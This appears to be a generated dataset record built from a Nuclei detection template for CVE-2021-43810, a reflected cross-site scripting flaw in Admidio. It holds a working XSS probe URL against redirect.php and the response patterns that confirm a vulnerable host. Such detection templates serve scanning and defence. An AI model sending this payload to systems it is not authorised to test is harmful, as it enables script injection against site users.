# Slot: 461dcefcda23dd14
## Domain
security/nuclei/medium

## Invariant
Admidio - Cross-Site Scripting

## Context
tags: cve2021, cve, admidio, xss, vuln
cwe: CWE-79
provenance: nuclei-templates/http/cves/2021/CVE-2021-43810.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/adm_program/system/redirect.php?url=javascript://%250aalert(document.domain)']

## Gate
- word part=body values=['please click <a href="javascript://%0aalert(document.domain)" target="_self">'] cond=or
- word part=header values=['text/html'] cond=or
- status part=body values=[200] cond=or

## Embedding
5fH89h3z6Ab7ARD4Cg4F+fQXDwkEFf7l9w4L7vzK+/0A/wn/Avj5FgoJ+Qf4+fsDCAoMAfcI9/IP/vQNAgrFIAQP/vX1BfL//BUKEQjnAez2Avf8Bwv9Gh7+9ekjCuP6HPn7ffEB9f0GBOfqBxH+ARreBu72+gAD/vMM+wYN/hf4EgcKCAgFAwEAGPT5BAD3ARbyFPXuCSrvDO0NDf72DwTy/TQG1AAVB/r47Qfa9vgEDwUJAe/wIgX68fT/BfH0+A4CDQYPEu0iG/sB7AEE8QMD7hANAd8D8BsXDOgM/IH69Q3q5f/++QYfFv7Y7AQX5fb+AfT8AwsGKgkG+AUDD+II/gcLCgb4/P3hD/IA+wwA/wb+EwQD4AH9AhwB7f4PCAPfIf4IHgAFAgri+PMMBPv99goV9QMMCfDy7vwN/Jz4BALr9RXb5xUJBwcR9xwU9gT6//83D/T/7hMLA/MHEQkODf8EEPzpAOvvAPANDQv6/QPt8QsMBfD0/A7+BRDh

## Metadata
- source: marked
- severity: medium
